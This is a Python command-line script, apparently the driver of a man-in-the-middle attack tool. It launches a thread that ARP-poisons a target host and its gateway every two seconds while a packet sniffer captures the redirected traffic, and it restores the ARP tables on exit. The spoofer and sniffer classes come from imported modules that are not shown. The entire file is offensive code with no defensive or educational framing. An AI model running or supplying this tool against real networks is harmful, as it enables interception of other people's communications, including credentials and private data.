import argparse
from spoofing import arp_spoofer
from sniffing import NetworkSniffer
import threading
import sys

def get_args():
    parser = argparse.ArgumentParser()
    parser.add_argument("-t", "--target", dest="target_ip", help="Target IP", required=True)
    parser.add_argument("-g", "--gateway", dest="gateway_ip", help="Gateway IP", required=True)
    parser.add_argument("-i", "--interface", dest="interface", help="Interface", required=True)
    return parser.parse_args()

def main():
    args = get_args()
    spoofer = arp_spoofer(args.target_ip, args.gateway_ip)
    sniffer = NetworkSniffer(args.interface)

    try:

        stop_spoofing = False
        def run_spoofing():
            while not stop_spoofing:
                spoofer.spoof(args.target_ip, args.gateway_ip)
                spoofer.spoof(args.gateway_ip, args.target_ip)
                import time
                time.sleep(2)

        spoof_thread = threading.Thread(target=run_spoofing)
        spoof_thread.start()

        print("[+] MitM started. Sniffing packets...")
        sniffer.sniff()

    except KeyboardInterrupt:
        print("\n[-] Stopping... Restoring ARP Tables...")
        stop_spoofing = True
        spoofer.restore(args.target_ip, args.gateway_ip)
        spoofer.restore(args.gateway_ip, args.target_ip)
        sys.exit()

if __name__ == "__main__":
    main()